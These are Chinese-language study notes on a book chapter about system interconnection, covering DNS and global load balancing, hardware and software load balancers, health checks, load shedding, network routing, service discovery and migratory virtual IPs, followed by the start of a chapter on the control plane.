**9.2.2 Load Balancing with DNS（p173）**

**DNS 轮询（round-robin）负载均衡**是最古老的技术之一，可追溯到 Web 早期。它工作在 OSI 的**应用层（第 7 层）**，但**不是在服务请求期间工作，而是在地址解析期间工作**。

> [!info] 建议复习原书图表：第 174 页 - DNS round-robin
> `ns1.example.com` 为 `shipping.example.com` 轮流返回 `10.1.1.141` / `10.1.1.142`（分别指向 `shipping1` / `shipping2`）。核心结论：**DNS 只是把"连接"分发出去，并不是把"负载"分发出去**——它无从得知实例是否健康、是否繁忙。

> [!warning] DNS 轮询的五个硬伤
> 1. **池中所有实例必须能被调用方直接路由到**：它们可以躲在防火墙后面，但**前端 IP 必须可见且可达**。
> 2. **控制权过多地落在客户端手里**：客户端直连其中一台服务器，**当某个实例挂掉时没有任何重定向流量的机会**。
> 3. **DNS 服务器对实例健康一无所知** → 它会**继续把已经"烤焦"（toast）的实例的 IP 发出去**。
> 4. **轮询不保证负载均匀分布，只保证初始连接均匀分布**：有些客户端消耗的资源远多于其他客户端，导致负载不均；某台实例变忙时 DNS 服务器无从得知，**照旧每隔 11 个连接（或 whatever）就往那台摇摇欲坠的实例上送一个**。
> 5. **对长运行的企业级系统尤其不合适**：**任何使用 Java 内置类的程序都会缓存它从 DNS 收到的第一个 IP 地址**，保证未来每一次连接都打到同一实例，**彻底废掉负载均衡**。

**9.2.3 Global Server Load Balancing with DNS（p175）**

DNS 在跨实例负载均衡上有足够多的限制，通常值得往上走一层。**但有一个地方 DNS 特别擅长：全局服务器负载均衡（GSLB）。**

> [!info] 建议复习原书图表：第 175 页 - GSLB 拓扑
> 北美与欧洲各有一套 **GSLB-aware DNS server**（公网 IP `162.159.24.4` / `204.74.70.31`），各自对应一个 **Local Load Balancer**，后面是本地的 Service Instances 池（私有 IP `10.28.100.xx` / `10.147.212.xx`）；`price.example.com` 在两个地区各有不同公网 IP（`151.101.116.133` / `184.72.248.171`）；GSLB 服务器对池做 **health checks**。核心结论：**GSLB 只在"把请求送到某个池的 VIP"这一层工作，池内分发交给本地负载均衡器。**

**GSLB 的两个关键技巧：**

1. **每个位置的池都有一个指向负载均衡器的 IP。GSLB 的职责只是把请求送到某个池的 VIP。** GSLB 通过各位置的**专用 DNS 服务器**工作：普通 DNS 服务器只有一个静态的名字-地址数据库，而 **GSLB 服务器会跟踪各池的健康状况与响应速度，只有通过健康检查才会把底层地址交出去**。如果池离线，或者没有任何健康实例可以服务请求，**GSLB 服务器连这个池的 IP 都不会给出**。
2. **不同的 GSLB 服务器可以对同一个请求返回不同的 IP** —— 用于在多个本地池之间均衡，或**为客户端提供最近的服务点（point of presence）**。注意：**网络意义上的"近"并不总是符合你对地理距离的直觉**。

> [!info] 建议复习原书图表：第 176 页 - 两个 GSLB 服务器给出不同答案
> 调用方查 `price.example.com` → **两个 GSLB 服务器都可能响应**，欧洲的返回 `184.72.248.171`，北美的返回 `151.101.116.113` → 客户端在欧洲，**大概先收到 `184.72.248.171`** → 客户端直连该地址，由本地负载均衡器照常分发。核心结论：**GSLB 发生在名字解析层，解析完成后它就"出画"了（out of the picture）；真正的调用与响应是穿过本地负载均衡器（有时叫 local traffic manager，作为反向代理）的。**

> [!note] 两层、两类设备的可到达性要求
> 这个方案**要求调用方既能到达全局流量管理器，也能到达本地流量管理器**。
> 实践中的 GSLB 远不止基础用法：全局流量管理器可以在路由决策上叠加**大量智能**——比如前图假设每个 GSLB 服务器只知道本地池，但**真实部署中每个服务器都配置了所有池，只是优先就近发送**（这样当只有远端池可用时就能把流量导过去）。它们还能应用**加权分发**和**一大堆负载均衡算法**，可用于**灾难恢复策略**，甚至**滚动部署流程**。

**9.2.4 Availability of DNS（p176）**

> [!warning] DNS 本身挂了怎么办？
> **当那些负责应答查询的服务器本身不可用时，会发生什么？调用方连怎么找到服务都不知道，服务的可用性做得再好也毫无意义。**
>
> DNS 容易被忽视，**因为它是"隐形基础设施"的一部分。但一次 DNS 故障可以产生巨大影响。**
>
> **对 DNS 服务器而言，重点是多样性（diversity）：**
> 1. **不要把 DNS 托管在与生产系统相同的基础设施上**；
> 2. 确保你有**不止一家 DNS 提供商**，服务器位于**不同位置**；
> 3. **你的公共状态页（public status page）要用又另一家 DNS 提供商**；
> 4. 确保**不存在任何一种故障场景会让你一个能用的 DNS 服务器都不剩**。

**9.2.5 Remember This（p176）**

> [!tip] DNS 小节速记
> - **服务不常变化时**，用 DNS 来调用服务。
> - **DNS 轮询**提供了一种低成本的负载均衡方式。
> - **"发现"是一个人工过程**：DNS 名字是在配置里提供的。
> - **DNS 与本地负载均衡器配合**，在**全局流量管理**上表现很好。
> - **DNS 主机的多样性至关重要**：不要让 DNS 主机与生产服务依赖同一套基础设施。

#### 9.3 Load Balancing（p177）

今天我们构建的东西**几乎都使用水平可扩展的实例农场**，实现请求/应答语义。**水平扩展有助于整体容量和韧性，但也引入了负载均衡的需求。** 负载均衡的全部意义就是**把请求分发到一组实例上，以便在尽可能短的时间内正确服务所有请求**。上一节看的是 DNS 轮询这种被动方式，本节看**主动负载均衡**——在调用方与提供方实例之间**串接（inline）**一件硬件或软件。

> [!info] 建议复习原书图表：第 178 页 - 负载均衡器与 VIP / pool
> 一台 Load Balancer 的 NIC 上绑着 **VIP 1 ~ VIP 4**，每个 VIP 映射到一个或多个 **pool**（pool 1 ~ pool N），每个 pool 下面是一组 Service Instances；旁边还有 **admin interface**。核心结论：**一个物理网口上可以绑几十个 VIP**，VIP 是"服务地址"这一层抽象，pool 才是策略与实例的载体。

**VIP 与 pool 的概念：**

所有类型的主动负载均衡器都在**一个或多个 IP 地址上的一个或多个 socket** 上监听。这些 IP 通常被称为 **"virtual IPs" 或 "VIPs"**。**负载均衡器上一个物理网口可能绑着几十个 VIP**（如上图）。**每个 VIP 映射到一个或多个 "pool"**。一个 pool 定义了底层实例的 IP 地址**以及大量策略信息**：

| pool 的策略维度 | 说明 |
|---|---|
| **要使用的负载均衡算法** | |
| **对实例执行什么样的健康检查** | |
| **对客户端会话施加何种 stickiness（粘性），如果有的话** | |
| **当没有任何 pool 成员可用时，如何处理 incoming requests** | |

> [!warning] 对调用方应当透明 + 一个常被搞错的细节
> **对调用方应用来说，负载均衡器应该是透明的。** 至少在它正常工作时是这样——**如果客户端能察觉到负载均衡器的存在，那它多半是坏的。**
>
> 躲在代理服务器后面的服务提供方实例，**生成 URL 时必须使用 VIP 的 DNS 名，而不是它们自己的主机名**（而且它们本来就不该用自己的主机名！）。

**9.3.1 Software Load Balancing（p178）**

软件负载均衡是**低成本方案**：用一个应用监听请求，然后把它们分发到实例池上。这个应用本质上就是一个**反向代理服务器**。

> [!info] 建议复习原书图表：第 179 页 - 反向代理
> `www.example.com` 上的 Reverse Proxy Server 把请求扇出到 `ws1.example.com`（Web Server 1）。核心结论：**普通代理是把许多出向调用复用成一个源 IP；反向代理恰恰相反——它把进入单一 IP 的调用解复用（demultiplex）并扇出到多个地址。**

> [!tip] 正向代理 vs 反向代理（一句话区分）
> - **普通代理**：把**许多出向调用复用（multiplex）成单一源 IP**。
> - **反向代理**：把**进入单一 IP 的调用解复用（demultiplex）并扇出到多个地址**。
>
> **Squid、HAProxy、Apache httpd、nginx** 都能当出色的反向代理负载均衡器。

> [!warning] 反向代理的三个实操要点
> 1. **它们也不完全透明**。与 DNS 轮询一样，反向代理是在**应用层**做手脚的，虽说适应它们并不繁重。
> 2. **记录请求的源地址是没用的**，因为那只会是代理服务器。**表现良好的代理会加上 `X-Forwarded-For` 头**，服务方可以用自定义日志格式来记录真正的来源。
> 3. **可以配置反向代理缓存响应**，从而减轻服务实例的负载。如果服务实例是系统的容量瓶颈，把这部分流量卸载掉能提升整体容量；**当然，如果负载均衡器本身就是瓶颈，那就毫无效果。**
>
> **世界上最大的反向代理"集群"是 Akamai。** Akamai 的基础服务功能上与缓存代理完全一致，优势在于**有大量靠近最终用户的服务器**，但逻辑上是等价的。

> [!note] 反向代理的容量天花板
> **因为反向代理参与每一个请求，它很快就会成为负担。一旦你开始考虑在你的反向代理前面再加一层负载均衡，就是时候看看别的方案了。**

**9.3.2 Hardware Load Balancing（p179）**

硬件负载均衡器是**专用网络设备**（如 F5 的 Big-IP 产品线），扮演与反向代理类似的角色，提供同样的拦截与重定向能力。**因为它们更靠近网络层工作，能提供更好的容量和吞吐量。**

> [!info] 建议复习原书图表：第 180 页 - 硬件负载均衡器与健康检查
> `www.example.com` 的 HW Load Balancer 把 `GET /index.html` 分给 `ws1` / `ws2`，同时还周期性发出 **`GET /healthy.html`** 做健康检查。核心结论：**硬件 LB 在做业务分发的同时，独立地对每个实例做健康探测，把"探测到的不健康实例"从分发列表里摘掉。**

> [!tip] 硬件 LB 的能力
> - **应用感知**，可在 OSI 的**第 4 到第 7 层**做交换。实践中这意味着**可以对任何面向连接的协议做负载均衡，不只是 HTTP 或 FTP**——作者见过它们成功用于给一组**自身没有负载管理器**的搜索服务器做均衡。
> - 它们还能**把整个站点的流量交给另一个站点**，这对**把流量转移到灾备站点**特别有用，可与 GSLB 配合工作。
>
> **最大的缺点当然是价格**：低端配置**预计要付五位数**；高端配置轻松**达到六位数**。

**9.3.3 Health Checks（p180）**

> [!abstract] 负载均衡器最重要的服务之一
> **负载均衡器不会把流量发给连续失败一定次数健康检查的实例。** 检查的**频率**和**失败次数**都是**每个 pool 可配置**的。（详见 8.3.11 Health Checks, p169。）
>
> 一句话标准：**好的健康检查确保的是"请求能够成功"，而不只是"服务正在监听一个 socket"。**

**9.3.4 Stickiness（p181）**

负载均衡器还可以尝试**把重复的请求导向同一个实例**。当你有**有状态服务**（比如应用服务器里的用户会话状态）时这很有帮助：**把相同请求导向相同实例能给调用方更好的响应时间，因为必要的资源已经在那台实例的内存里了。**

> [!warning] 粘性会话的代价与两种分组方式
> **缺点：粘性会阻碍负载在机器间均匀分布**——如果某台机器碰巧拿到了几个长生命周期的会话，你会发现它"发烫"（running hot）一段时间。
>
> **如何把"重复的请求"分组到一个逻辑会话？**
> - **方式一（常见）**：负载均衡器在**对第一个请求的响应上附加一个 cookie**，后续请求**按该 cookie 的值哈希**到某个实例。
> - **方式二**：**假定来自某个特定 IP 地址的所有入向请求属于同一会话**。
>
> **方式二会严重出错的两种情况**：① **负载均衡器上游还有一个反向代理**（那所有请求看起来都来自同一个 IP）；② **你的很大一部分客户是通过他们自己网络的出向代理访问你的**（"说的就是你，AOL！"）。

**9.3.5 Partitioning Request Types（p181）**

另一种有用的用法是**"基于内容的路由"（content-based routing）**：用入向请求 URL 里的某些东西把流量路由到某个 pool 或另一个。例如：**搜索请求去一组实例，注册请求去另一组**；一个大规模数据提供商可以把**长查询**导向一部分机器，把**快速查询**聚到另一组机器上。

> [!note] 前提
> 当然，**请求里必须有某种东西对负载均衡器是可见的（evident）**。

**9.3.6 Remember This（p181）**

> [!warning] 组织层面的提醒
> **负载均衡器是服务交付不可或缺的一部分，我们再也不能把它们仅仅当作网络基础设施的一部分。**
> 负载均衡在**可用性、韧性、伸缩**中都扮演角色。**由于这么多应用属性都依赖它们，在构建服务和规划部署时就把负载均衡设计纳入进去是值得的。**
> **如果你的组织把负载均衡器当成"那边那些东西"、由别的团队管，那你甚至可以考虑在网络里的硬件负载均衡器之后、完全由你自己掌控的位置，实现一层软件负载均衡。**
>
> - 负载均衡创造 **VIP**，VIP 映射到实例池。
> - **软件**负载均衡器工作在应用层：**低成本、易于运维**。
> - **硬件**负载均衡器能达到远高于软件的规模，但需要**直接的网络访问和特定的工程技能**。
> - **健康检查**是负载均衡器配置中至关重要的一环。
> - **会话粘性**能为有状态服务改善响应时间。
> - 如果你的服务在**工作负载被分区**时能更高效处理，考虑**内容感知的负载均衡**。

#### 9.4 Demand Control（p182）

> [!abstract] 从"玻璃房子里的主机"到"全世界都能压垮你"
> 在玻璃房子里跑主机的"美好旧时光"里，我们能预测每天的工作负载长什么样：操作员会测量某个作业需要多少 **MIPS**（每秒百万条指令……现在别笑，那些机器已经尽力了）。**那些日子早已远去。我们今天的大多数服务都直接或间接地暴露给全世界的全部人口。**
>
> **我们的日常现实是：世界随时可能压垮我们的系统。没有天然的保护。我们必须自己造出来。**
>
> **两个基本策略：要么拒绝工作（refuse work），要么向外扩展（scale out）。**

**9.4.1 How Systems Fail（p182）**

> [!abstract] 全书最重要的一句判断之一
> **每一个失败的系统，都是从某处的队列（queue）开始积压（backing up）的。**
>
> 思考请求/应答型工作负载时，我们要考虑**被消耗的资源**以及**获取这些资源的队列**。这将让我们决定**在哪里切断新请求**。

**资源一：socket（ ephemeral sockets）**

每个请求在它穿过的每一层显然都要消耗一个 socket。**请求在实例上处于活动状态时，该实例可用于新请求的临时 socket 就少一个。** 事实上，**请求完成后那个 socket 还要被占用一小段时间**（见 TIME_WAIT 与 bogons，p185）。

**可用 socket 数与服务每秒能处理的请求数之间存在关系，而这个关系取决于请求的持续时间（它们通过 **利特尔法则** Little's law 相关联）：**

$$L = \lambda W$$

> [!warning] "非线性化"（going nonlinear）
> **你的服务越快消化掉请求，它能处理的吞吐就越大。** 但我们现在讨论的是**高负载下的系统**。服务在高负载下变慢是自然的，**但那意味着：恰恰在最多请求涌进来的时候，可用于接收请求的 socket 越来越少！** 我们称之为 **"going nonlinear"**，而且我们**不是**在褒义上使用它。

**资源二：NIC 上的原始 I/O 带宽**

不管你的机器有多少虚拟 NIC、实例打开了多少 socket，**以太网本质上是一个串行协议**。把数据包推过线缆需要时间：**端口忙的时候你想发的任何包都只能排队**。反过来，**应用只有在就绪时才接收数据包**：这期间到达 NIC 的任何数据都必须被缓冲，直到应用对 socket 调用某种形式的 read。

- **发送侧和接收侧都为这些缓冲区分配了有限的 RAM**。**任何进入这些缓冲区的数据都必须排着队走完。**
- **写缓冲区满时，TCP 栈不接受任何新的 write，write 调用会阻塞。**
- **读缓冲区满时，栈不接受任何新的入向数据，连接会停摆**（最终这会**反压（back up）到发送方应用**，那里的 write 调用也会阻塞）。

> [!question] 应用什么时候最可能慢于从 TCP 缓冲区读取？
> **恰恰在它处于高负载的时候** —— 又是一个非线性效应。（呼应 **背压**）

**资源三：listen queue（监听队列）**

TCP 连接请求可以**通过三次握手，但之后必须等待应用 accept 这个连接**。应用调用 accept 时，服务器的 TCP 栈把连接从 listen queue 中取出，交给它做读写。（三次握手回顾见 p37。）

- **如果连接请求在队列里待得够久，客户端最终会放弃并弃掉连接。**
- **如果 listen queue 满了，尝试连接的客户端会经历一连串延迟重试，然后最终放弃。**

**外推到整条调用树：**

外部请求越深入系统，就在**每一层激活资源**，直到工作被消化。**网络边缘的一个请求可能翻译成一棵穿过许多层内部结构的、成树状的服务请求。** 每个请求都意味着**对提供方 listen queue 的瞬时负载**，以及**对其 socket 和 NIC 的持续负载**。高负载下这些资源被持有得更久，进一步延长了新进来工作的响应时间。**到某个点上，一个或多个服务的响应时间超过了调用方的超时**——调用方会停止等待原请求的响应，并且**很可能向我们发起一次重试（恰恰是在最痛的时候！）**。

**9.4.2 Preventing Disaster（p183）**

> [!tip] 结论：负载卸载（load shedding）
> 有了上面的视角就能看出，**高负载下最好的做法就是把我们无法及时完成的工作拒之门外。这叫"load shedding"，是控制入向需求最重要的方法。**
>
> - **当 socket 的 listen queue 满时，卸载发生得非常快，而一次快速拒绝胜过一个缓慢的超时。**
> - **更一般地，我们希望尽可能早地卸载负载**，这样就能避免在拒绝请求之前先在好几层上占用资源。**靠近网络边缘的负载均衡器是理想位置。**

> [!tip] 如何让负载均衡器帮你卸载
> 1. **第一层服务上的良好健康检查**可以告知负载均衡器：响应时间太高了（即**高于该服务的 SLA**）。
> 2. **负载均衡器还需要被配置为：当所有实例都未通过健康检查时，回送 HTTP 503 响应码。** 这是对调用方的一个快速回应，意思是 **"too busy, try later"**。
> 3. **服务可以测量自己的响应时间**来帮助这件事；也可以**检查自己的运行状态**看请求是否会被及时应答。例如：**监控连接池的争用程度**，可以让服务**估算等待时间**；同理，服务可以**检查它自身依赖的响应时间**——如果那些依赖太慢且是必需的，健康检查就应该显示本服务不可用。**这就提供了跨服务层的背压（back pressure）。**

> [!warning] residence time（驻留时间）—— 一个极常见的度量错误
> **服务也应该有相对较短的 listen queue。**
> 每个请求都要**在 listen queue 里待一段时间 + 在处理上花一段时间**。我们把这两者之和称为 **"residence time"（驻留时间）**。**如果我们的服务需要在 100 毫秒或更短的时间内响应，那就是允许的驻留时间。**
>
> **很多人错在只测量自己的处理时间。这就是为什么服务自己觉得一切正常，而它的消费者却在抱怨它很慢。**
>
> **listen queue 是串行的，而处理是多线程的，所以排队时间最终会支配处理时间。**

> [!note] 排队数学与 listen queue 长度的启发式公式
> 这里的排队数学有点棘手，**当你撞上边界和最大队列长度时，**利特尔法则** 并不太适用**。你需要知道这个服务是**直接暴露给 Internet**（**实际需求源近乎无限**），还是**内部服务**（**需求群体有限**）。想精确建模可以看 Dr. Neil Gunther 的 **"PDQ" analyzer toolkit**。
>
> **想用一个启发式（heuristic）的话：**
>
> $$\text{listen queue length} \approx \left(\frac{\text{maximum wait time}}{\text{mean processing time}} + 1\right) \times (\text{request handling threads}) \times 1.5$$
>
> 即：**（最大等待时间 ÷ 平均处理时间 + 1）× 请求处理线程数 × 1.5**。这是一个合理的**起点**。

> [!tip] listen queue purge（监听队列清洗）
> **因为客户端会重试 TCP 连接，当服务跟不上需求时，跑一个 "listen queue purge" 也很有用。** 这是一种与 **"yellow alert" / "red alert"** 状态配套的**自我觉察**。
> 一次 listen queue purge 看起来就是**一个紧凑循环：accept 连接，然后立刻用一个 canned rejection 应答**。例如你可以有一个字符串常量，内容就是：
> ```
> 503 Try Again\r\n\r\n
> ```

**9.4.3 TIME_WAIT and the Bogons（p185 边栏）**

> [!info] 为什么需要 TIME_WAIT
> **一个已关闭的 socket 会在 TIME_WAIT 状态待一会儿，以确保任何在 Internet 上游荡的迷路数据包要么超时，要么到达后被丢弃。**
>
> **假设没有 TIME_WAIT 状态**：服务器可以关闭 socket 32768，然后把它重新分配给一个新请求。与此同时，一个**从旧连接遗留下来、被延迟的数据包**可能到达。**在极罕见的情况下，它甚至可能带有一个恰好符合服务器期望的序列号。** 服务器会看起来**凭空收到了一些诡异数据**——当前客户端并没有发送它，而 TCP 流就此失去同步。
>
> **这样的数据包被称为 "bogon"，而 TIME_WAIT 就是"反 bogon"保护。**

> [!tip] 实操建议
> **只在数据中心内部处理工作的服务，可以把 TIME_WAIT 设得很低**以释放那些临时 socket。**只要务必相应地把机器上 TCP 的默认 packet "time to live" 设置调低。** 在 Linux 上，看看 **`tcp_tw_reuse`** 这个内核设置。

**9.4.4 Remember This（p185）**

> [!tip] 需求控制速记
> 除非你的服务是在一个山洞里用一箱废件搭出来的，否则它大概都得应对**互联网规模（Internet-scale）的负载**——要么直接处理来自全世界人的请求，要么服务于某段确实处理这些请求的代码。**我们无法控制这个人群的流量模式和善变行为，所以我们的服务必须在负载过重时保护自己。**
>
> - **尽可能在靠近边缘的地方拒绝工作**。它越深入你的系统，占用的资源就越多。
> - **提供健康检查**，让负载均衡器能够保护你的应用代码。
> - **当你的响应时间会引发重试时，就开始拒绝工作。**

#### 9.5 Network Routing（p186）

> [!abstract] 问题的由来
> 由于数据中心里的机器通常有**多个网络接口**，就会不时出现"**特定种类的流量应该走哪个接口**"的问题。例如常见的一台机器：**前端网络接口**接在一个 VLAN 上与 web 服务器通信，**后端网络接口**接在另一个 VLAN 上与数据库服务器通信。这种情况下，**必须告诉服务器要用哪个接口才能到达某个特定目的 IP。**

- **就近的服务器路由通常很简单**：基于子网地址即可。上面那个例子里，后端接口大概与数据库服务器同子网，前端接口大概与 web 服务器同子网。
- **涉及远距离服务（可能是第三方服务）时，路由就复杂一些。**

**现代操作系统如何自动路由：**

机器拉起它的主 NIC 时，**用该 NIC 的主 IP 地址作为"默认网关"（default gateway）**，这成为主机路由表的**第一条**。随着主机与它的交换机混熟，它们**互相八卦（gossip about routes）**，主机更新自己的路由表。**应用发包时，主机拿目的 IP 去查路由表，看是否知道如何把这个包朝目的地推进一跳。** 大多数时候这"就是能工作"。

> [!warning] 真实风险：PII 走错网卡，而且你根本不知道
> 偶尔会出问题：**当主机觉得多条路由都看似合理、但实际上并不等价时**。
>
> 考虑一个由**密切业务伙伴**提供的服务。如果这个集成涉及**个人身份信息（PII）**，你可能会**搭一条 VPN**，而不是把敏感数据直接发到公网。**取决于一大堆你无法控制的配置选项，VPN 和主交换机可能都会宣告（advertise）能够到达目的地址的路由。**
>
> - **最好的情况**：你在测试期间就发现这个问题，因为**什么东西都到不了伙伴的服务**——你的服务打不开 socket，得到 **"destination unreachable"** 响应。**为什么这是最好的情况？因为"一致性报错"远胜于"间歇性成功"。**
> - **坏的情况**：如果主机**恰好以正确的顺序**收到路由宣告，它可能把那些敏感包**通过 VPN 发送**；如果**顺序错了**，它可能尝试通过**前端网络——也就是公网**发送。**那就祈祷伙伴的网络做得更好、不会接受这些连接吧。否则，那些 PII 就会以明文发到公网上。**
> - **更糟的是**：你的服务**看起来在正常工作**，所以你**根本不会知道这件事正在发生**。
>
> **解法一：静态路由定义（static route definitions）。** 网络管理员**官方不赞成**静态路由，但**有时它是唯一的办法**。
> **解法二（越来越常见）：软件定义网络（SDN）。** 它与虚拟化基础设施和容器化基础设施天然配套：容器和 VM 使用**虚拟 IP 地址、VLAN  tagging 和虚拟交换机**创造一种**"网络之上的网络"**。数据包仍然跑在同样的线缆上，**但宿主机的 IP 地址不参与其中**。这让虚拟交换机可以独立于物理交换机运作：它们**可以从私有池分配 IP、给这些 IP 挂 DNS 名来标识服务、并动态创建防火墙和子网**。

> [!info] 真实案例：Unreliable Enumeration（p187 边栏）
> 在一个客户环境里，作者发现**两台机器给它们的网络接口编的顺序不一样**。两台机器跑**同一版本、同一操作系统**，**硬件型号相同**。但不知怎么的，**一台机器上最左边的网口表现为第一个网络接口，而另一台机器上最左边的网口表现为第二个网络接口**。
>
> 想象一下：**"eth0" 在一台机器上是主 NIC，而在另一台机器上是 "eth1"**——然而**两台机器的 "eth0" 都接在前端交换机上**。这意味着：第一台机器的默认网关被正确设置到了面向公网的交换机上，而**第二台机器正试图用一个管理交换机来发送它所有的流量**。
>
> 最终他们在**主机管理控制器（host management controller）**里找到了一个底层 override（类似 PC 上的 BIOS 设置）。不知为何，两台机器到货时配置略有不同，**可能是因为它们是在不同时间采购的**。

> [!tip] 一条可执行的建议
> 把路由问题搞对，需要**关注每一个集成点**。搞错会带来**可用性下降**，或者更糟——**客户数据泄露**。
> **对于每一个到远程系统的连接，我建议用电子表格或数据库保留一份记录：目的地名称、地址、以及期望的路由。** 反正**将来总有人需要这些信息去写防火墙规则**。

#### 9.6 Discovering Services（p188）

> [!abstract] 什么时候才真正需要服务发现
> 有两种情况下服务发现变得重要：**① 你的组织服务太多，DNS 管理已经不现实；② 你处在一个高度动态的环境中。** 基于容器的环境通常**同时满足这两条**，但这不是唯一情况。

**"服务发现"其实有两部分：**

| 部分 | 内容 |
|---|---|
| **1. 宣告（announce）** | 服务实例**宣告自己**以开始接收负载的方式。这**用动态 pool 取代了静态配置的负载均衡器 pool**。**任何类型的负载均衡器——硬件的或软件的——都能做到这一点，并不需要什么特殊的"cloud aware"负载均衡器。** |
| **2. 查找（lookup）** | 调用方需要知道**至少一个 IP 地址**才能联系某个服务。**对调用方来说，查找过程可以看起来就是一次简单的 DNS 解析**，哪怕背后是某个超级动态的、服务感知的服务器在提供 DNS 服务。 |

> [!warning] 四条硬提醒
> 1. **服务发现本身也是一个服务。它会失败，也会被压垮。客户端把结果缓存一小段时间是个好主意。**
> 2. **最好不要自己造服务发现。** 就像 **连接池** 和加密库一样——**写一个"能工作"的，和写一个"永远能工作"的，中间有天壤之别。**
> 3. 你可以在 **Apache ZooKeeper 或 etcd** 这样的分布式数据存储之上构建服务发现机制。此时要用一个库把底层访问包起来，让使用这些数据库**既更容易也更可靠**。
> 4. **CAP 视角下的取舍**：**ZooKeeper 是一个 "CP" 系统**——意味着**当发生网络分区时（而网络分区一定会发生），某些节点不会应答查询或接受写入**。由于客户端需要可用，**它们必须有一个回退方案：使用其他节点或之前缓存的结果。指望每个客户端都自己实现这种行为是不合理的。**（Pinterest 发表过一篇关于用 ZooKeeper 做服务发现的很好的经验报告。）
>
> **HashiCorp 的 Consul** 在"分布式数据库"这一点上与 ZooKeeper 相似，但 **Consul 的架构把它放在 "AP" 阵营**：发生分区时**它宁愿保持可用，并承担信息陈旧的风险**。此外**它还处理健康检查**。
>
> **另一些服务发现工具直接与 PaaS 平台的控制平面集成**：例如 **Docker Swarm** 启动容器运行服务实例时，**会自动把它们注册到 swarm 的动态 DNS 和负载均衡机制里**。

> [!note] 作者诚实的结论（这个领域在飞速演进）
> 这些工具**各有各的取舍**：覆盖的范围不同，在故障场景下的行为也各不相同。事实上**每一个都能单独占一章**，写满关于锋利边缘的警告、以及"工具功能"与"你的应用职责"之间边界的详细讨论。**而这样的章很可能在本书付印（甚至出 epub）时就已经过时了。**
>
> **这里不存在即插即用的可替换性（no plug-and-play replaceability）。选一个不是件简单的事，而换一个会有影响深远的后果。**
> **唯一的真实答案就是：做好功课，并承诺用你选的那个工具去解决实施中的挑战。**

#### 9.7 Migratory Virtual IP Addresses（p189）

> [!abstract] 场景：active/passive 集群的地址接管
> 假设托管一个**关键的、但原生并不支持集群**的应用的服务器挂了。它 failover 节点上的**集群服务器**注意到**缺少来自故障服务器的定期心跳**，于是判定原服务器已失败。它**在备用服务器上启动该应用**（包括挂载任何需要的文件系统），**并接管分配给集群网络接口的虚拟 IP 地址**。

> [!warning] 术语警告："virtual IP" 这个词被重载（overloaded）了
> 一般而言，它指的是**一个并不严格绑定到某个以太网 MAC 地址的 IP 地址**。
> - **集群服务器**用它来在集群成员之间**迁移地址所有权**；
> - **负载均衡器**用 VIP 把**许多服务**（每个都有自己的 IP）**复用到较少数量的物理接口**上。
>
> **这里有重叠**：负载均衡器通常**成对出现**，所以"作为服务地址的 VIP"同时也可以是一个"作为可迁移地址的 VIP"。

**工作方式**：这种 VIP **可以在需要时从一个 NIC 移到另一个 NIC**。**任何给定时刻，恰好有一台服务器声明（claim）这个 IP 地址。** 需要迁移时，集群服务器与操作系统协作，在 TCP/IP 栈的**较低层做一些"好笑的事"（funny stuff）**：**把该 IP 地址关联到一个新的 MAC 地址（硬件地址），并宣告新路由（ARP）**。

> [!info] 建议复习原书图表：第 190 页 - VIP 在 active 节点失败前后的迁移
> **Before Failover**：Server 1 active（Real IP `172.16.64.190`）、Server 2 passive（Real IP `172.16.64.191`），Virtual IP `172.16.67.10` 挂在 Server 1 上，两者都接 Switch 1。
> **After Failover**：Server 1 failed、Server 2 active，**Virtual IP `172.16.67.10` 移到了 Server 2 上**。
> 核心结论：**客户端只用 VIP 的 DNS 名连接，绝不用集群里任何一台节点的主机名**——这样无论当前哪个节点持有该 IP，客户端连的都是同一个名字。

> [!warning] 三个必须知道的限制
> 1. **这种方式无法迁移应用的内存状态**，因此**任何关于交互的非持久状态都会丢失**。对数据库而言，**这包括未提交的事务**。
> 2. **某些数据库驱动——如 Oracle 的 JDBC 和 ODBC 驱动——会自动重新执行那些因 failover 而中止的查询。但 update、insert 或存储过程调用不能被自动重复。** 因此，**任何通过 VIP 调用数据库的应用，都必须准备好在发生这种 failover 时收到一个 `SQLException`**。
> 3. **一般地，如果你的应用通过"可迁移 VIP"调用任何其他服务，它必须准备好：下一个 TCP 包不会发往与上一个包相同的接口。** 这会在**奇怪的地方**造成 `IOException`。**应用逻辑必须准备好处理这个错误——而且要和"destination unreachable"错误区别对待。**
>
> **如果可能，应用应该针对新节点重试它的请求**（但参见 **断路器** Circuit Breaker, p95，那里有关于重试的重要安全限制）。

#### 9.8 Wrapping Up（p191）

> [!note] 小结与过渡
> 本章看了**互联层**：实例在这里汇聚成系统。**负载均衡、路由、负载卸载、服务发现**是构建这一层时要考虑的关键问题。
>
> **取决于你的组织，你可能已经有现成的方案可以接入。这可能是很大的帮助，因为某些最强大的工具所需的运维支撑，让单个团队来承担会非常昂贵。**
>
> **接下来我们继续向外拉镜头，看如何控制这一整团由应用实例和基础设施工具组成的"大杂烩"（mélange）——在生产中运行的系统，要部署、监控、干预它，需要什么。**

---

### 第 10 章 Control Plane（p193）

> [!abstract] 本章定位：把 LEGO 散件拼起来
> 前面几章我们从裸金属一路向上，穿过一层层抽象与虚拟化，造出了一片跑在机器上的实例的海洋。**我们的软件像被打翻的一盒 LEGO 积木一样散落各处。把这些零件放到正确的位置、并把它们编织成一个还算连贯的整体，是"控制平面"的职责。**
>
> **控制平面（control plane）涵盖了所有在后台运行、用来让生产负载成功运行的软件和服务。**
>
> | 判据 | 归类 |
> |---|---|
> | **有生产用户数据穿过它** | **生产软件** |
> | **它的主要工作是管理其他软件** | **控制平面** |

> [!warning] 本章面临的现实困难：方案空间没有被良好地切分
> **在工具、包和厂商之间，解决方案空间并没有被很好地划分。绝不是"每列挑一个下载下来"那么简单。**
> - 有**重叠**，也有**空白**；
> - **并非每种组合都能协同工作**；
> - **没有任何单一的包能做到所有事**。
>
> 于是我们剩下**大量的集成工作**和**充足的试错**。

#### 10.1 How Much Is Right for You?（p193）

> [!abstract] 核心立场：控制平面的每一部分都是可选的
> 审视控制平面时请记住：**它的每一部分都是可选的。只要你愿意做一些取舍，任何一部分都可以不要。**

- 例 1（刺眼版）：**日志与监控**有助于**事后复盘、事故恢复、缺陷发现**。没有它，这些事全都会花更长时间，或者干脆不做。**如果你能忍受延长的停机，或者觉得"由 CEO 打电话告诉你软件挂了"也可以接受，那你就不需要这部分控制平面。**
